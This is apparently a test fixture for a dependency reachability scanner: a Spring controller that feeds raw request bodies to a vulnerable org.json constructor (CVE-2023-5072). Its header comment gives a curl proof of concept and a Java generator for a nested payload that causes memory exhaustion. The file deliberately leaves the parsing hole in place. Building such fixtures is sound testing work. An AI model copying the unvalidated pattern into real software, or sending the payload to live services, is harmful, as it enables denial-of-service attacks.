package com.example.demo.controller;

import org.json.JSONObject;
import org.springframework.http.ResponseEntity;
import org.springframework.web.bind.annotation.*;

/**
 * REACHABLE — CVE-2023-5072
 *
 * Уязвимый сценарий: пользовательский ввод из HTTP-запроса напрямую
 * передаётся в конструктор new JSONObject(String).
 *
 * Точка входа уязвимости: JSONObject(String source) в org.json <= 20230618.
 * Баг парсера позволяет строке скромного размера (~367 байт) вызвать
 * неограниченное потребление памяти → OutOfMemoryError → DoS.
 *
 * Цепочка вызовов для SCA/reachability анализатора:
 *   HTTP POST /api/parse
 *     → VulnerableController.parseJson(String)
 *       → new JSONObject(userInput)          ← уязвимый вызов
 *         → JSONObject.<init>(String)        ← org.json:json:20230227
 *
 * PoC-запрос (curl):
 *   curl -X POST http://localhost:8080/api/parse \
 *        -H "Content-Type: text/plain" \
 *        --data-binary @payload.txt
 *
 * payload.txt можно получить так (Java):
 *   private static String makeNested(int depth) {
 *       if (depth == 0) return "{\"a\":1}";
 *       return "{\"a\":1;\t\0" + makeNested(depth - 1) + ":1}";
 *   }
 *   String payload = makeNested(30); // длина ~367 байт, результат → OOM
 */
@RestController
@RequestMapping("/api")
public class VulnerableController {

    /**
     * Принимает тело запроса как строку и парсит его как JSON.
     * Никакой валидации или ограничения размера нет — уязвимость достижима.
     *
     * @param body тело HTTP-запроса (потенциально вредоносный JSON)
     * @return ключи распарсенного JSON-объекта
     */
    @PostMapping("/parse")
    public ResponseEntity<String> parseJson(@RequestBody String body) {
        // УЯЗВИМЫЙ ВЫЗОВ: пользовательский input без санитизации
        // передаётся прямо в конструктор JSONObject.
        // SCA-анализатор должен пометить этот путь как REACHABLE.
        JSONObject jsonObject = new JSONObject(body);

        return ResponseEntity.ok("Keys: " + jsonObject.keySet().toString());
    }

    /**
     * Дополнительный вариант: уязвимый вызов через промежуточный метод,
     * чтобы проверить межпроцедурный анализ достижимости.
     *
     * @param body тело запроса
     * @return количество ключей
     */
    @PostMapping("/parse-indirect")
    public ResponseEntity<String> parseJsonIndirect(@RequestBody String body) {
        int count = countKeys(body);
        return ResponseEntity.ok("Key count: " + count);
    }

    // Приватный helper — уязвимость за уровнем косвенности.
    // Тест на interprocedural reachability.
    private int countKeys(String rawJson) {
        JSONObject obj = new JSONObject(rawJson); // УЯЗВИМЫЙ ВЫЗОВ (indirect)
        return obj.length();
    }
}
